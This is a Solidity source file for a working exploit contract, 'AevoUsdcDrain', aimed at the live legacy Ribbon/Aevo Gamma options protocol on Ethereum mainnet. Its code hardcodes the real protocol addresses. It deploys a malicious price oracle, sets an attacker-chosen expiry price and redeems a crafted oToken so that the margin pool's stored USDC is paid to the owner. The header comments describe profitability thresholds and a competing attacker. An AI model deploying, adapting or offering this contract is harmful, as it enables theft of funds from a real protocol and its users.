// SPDX-License-Identifier: MIT
pragma solidity 0.8.20;

interface IERC20E { function balanceOf(address) external view returns (uint256); function approve(address,uint256) external returns (bool); function transferFrom(address,address,uint256) external returns (bool); function transfer(address,uint256) external returns (bool); }
interface IOracleE {
    function setAssetPricer(address,address) external;
    function getPricer(address) external view returns (address);
    function setExpiryPrice(address,uint256,uint256) external;
    function isDisputePeriodOver(address,uint256) external view returns (bool);
    function getPrice(address) external view returns (uint256);
}
interface IWhitelistE { function whitelistProduct(address,address,address,bool) external; function isWhitelistedOtoken(address) external view returns (bool); function isWhitelistedCollateral(address) external view returns (bool); }
interface IOtokenFactoryE { function createOtoken(address,address,address,uint256,uint256,bool) external returns (address); }
interface IMarginPoolE { function getStoredBalance(address) external view returns (uint256); }
interface IControllerE {
    struct ActionArgs { uint8 actionType; address owner; address secondAddress; address asset; uint256 vaultId; uint256 amount; uint256 index; bytes data; }
    function operate(ActionArgs[] calldata) external;
    function systemFullyPaused() external view returns (bool);
    function systemPartiallyPaused() external view returns (bool);
}
interface IOtokenE { function expiryTimestamp() external view returns (uint256); }

contract MockAssetE {
    string public name = "Mock Asset";
    string public symbol = "MOCK";
    uint8 public decimals = 18;
}

contract MaliciousPricerE {
    IOracleE public immutable oracle;
    address public immutable asset;
    uint256 public price;
    constructor(address _oracle, address _asset, uint256 _price) { oracle = IOracleE(_oracle); asset = _asset; price = _price; }
    function getPrice(address) external view returns (uint256) { return price; }
    function setPrice(uint256 p) external { price = p; }
    function setExpiry(uint256 expiry, uint256 p) external { oracle.setExpiryPrice(asset, expiry, p); }
}

/// @title EX-248 legacy Ribbon/Aevo Gamma USDC residual drain helper (NO-GO / guarded)
/// @notice At fresh Ethereum pin 26740814 max gross is 0.847765 USDC (<$5) and the stored balance is
///         contested by a competitor setup at blocks 26740087-26740094. `setup()` includes a hard
///         on-chain guard requiring stored USDC >= 5_000_000 units ($5), so it aborts at current state.
///         Kept complete for auditability/reproducibility; compile/test verified in evidence/fork_AevoFresh.t.sol.
contract AevoUsdcDrain {
    address public constant ORACLE = 0xb5711dAeC960c9487d95bA327c570a7cCE4982c0;
    address public constant WHITELIST = 0x9eb12e23d85760a478Ab7F51AbF1d62A80410b7b;
    address public constant OTOKEN_FACTORY = 0x4114b7C04bBbA682130cae2bA26FC5d2473B4Ddc;
    address public constant CONTROLLER = 0x4bec71A4Ac41eE9761440F6921DD17bA1C1213B1;
    address public constant MARGIN_POOL = 0x3c212A044760DE5a529B3Ba59363ddeCcc2210bE;
    address public constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    uint256 public constant MIN_PROFIT_UNITS = 5_000_000; // $5 NO-GO guard

    address public immutable owner;
    address public asset;
    address public pricer;
    address public otoken;
    uint256 public expiry;
    uint256 public expiryPriceTimestamp;

    constructor() { owner = msg.sender; }

    function setup() external {
        require(msg.sender == owner, "owner");
        require(otoken == address(0), "already setup");
        require(block.chainid == 1, "chain");
        require(!IControllerE(CONTROLLER).systemFullyPaused() && !IControllerE(CONTROLLER).systemPartiallyPaused(), "paused");
        uint256 stored = IMarginPoolE(MARGIN_POOL).getStoredBalance(USDC);
        require(stored >= MIN_PROFIT_UNITS, "EX-248 NO-GO: stored USDC < $5");

        require(IERC20E(USDC).transferFrom(msg.sender, address(this), 1), "usdc margin pull");
        asset = address(new MockAssetE());
        pricer = address(new MaliciousPricerE(ORACLE, asset, 1));
        IOracleE(ORACLE).setAssetPricer(asset, pricer);
        IWhitelistE(WHITELIST).whitelistProduct(asset, USDC, USDC, false);
        expiry = ((block.timestamp - 28800) / 86400 + 1) * 86400 + 28800;
        otoken = IOtokenFactoryE(OTOKEN_FACTORY).createOtoken(asset, USDC, USDC, 1, expiry, false);
        IERC20E(USDC).approve(MARGIN_POOL, type(uint256).max);

        IControllerE.ActionArgs[] memory actions = new IControllerE.ActionArgs[](3);
        actions[0] = IControllerE.ActionArgs({actionType:0, owner:address(this), secondAddress:address(0), asset:address(0), vaultId:1, amount:0, index:0, data:abi.encode(uint256(0))});
        actions[1] = IControllerE.ActionArgs({actionType:5, owner:address(this), secondAddress:address(this), asset:USDC, vaultId:1, amount:1, index:0, data:""});
        actions[2] = IControllerE.ActionArgs({actionType:1, owner:address(this), secondAddress:address(this), asset:otoken, vaultId:1, amount:1e8, index:0, data:""});
        IControllerE(CONTROLLER).operate(actions);
    }

    /// @notice One transaction after expiry: submit attacker expiry price for the new underlying.
    function setExpiryPrice() external {
        require(msg.sender == owner, "owner");
        require(otoken != address(0), "not setup");
        require(block.timestamp > expiry, "not expired");
        uint256 stored = IMarginPoolE(MARGIN_POOL).getStoredBalance(USDC);
        uint256 target = stored; // redeem all stored USDC units (capped by stored balance)
        uint256 highPrice = target * 100 + 1; // call strike=1; payout formula verified in fork test
        MaliciousPricerE(pricer).setExpiry(expiry, highPrice);
        expiryPriceTimestamp = block.timestamp;
    }

    /// @notice Next block/transaction after setExpiryPrice: redeem 1e8 oTokens, payout to owner.
    function redeem() external {
        require(msg.sender == owner, "owner");
        require(expiryPriceTimestamp != 0 && block.timestamp > expiryPriceTimestamp, "dispute not over");
        require(IOracleE(ORACLE).isDisputePeriodOver(asset, expiry), "not finalized");
        IControllerE.ActionArgs[] memory redeemActions = new IControllerE.ActionArgs[](1);
        redeemActions[0] = IControllerE.ActionArgs({actionType:8, owner:address(0), secondAddress:owner, asset:otoken, vaultId:0, amount:1e8, index:0, data:""});
        IControllerE(CONTROLLER).operate(redeemActions);
    }

    function rescue(address token, uint256 amount) external {
        require(msg.sender == owner, "owner");
        require(token != USDC || block.timestamp > expiry + 1, "locked margin");
        IERC20E(token).transfer(owner, amount);
    }
}
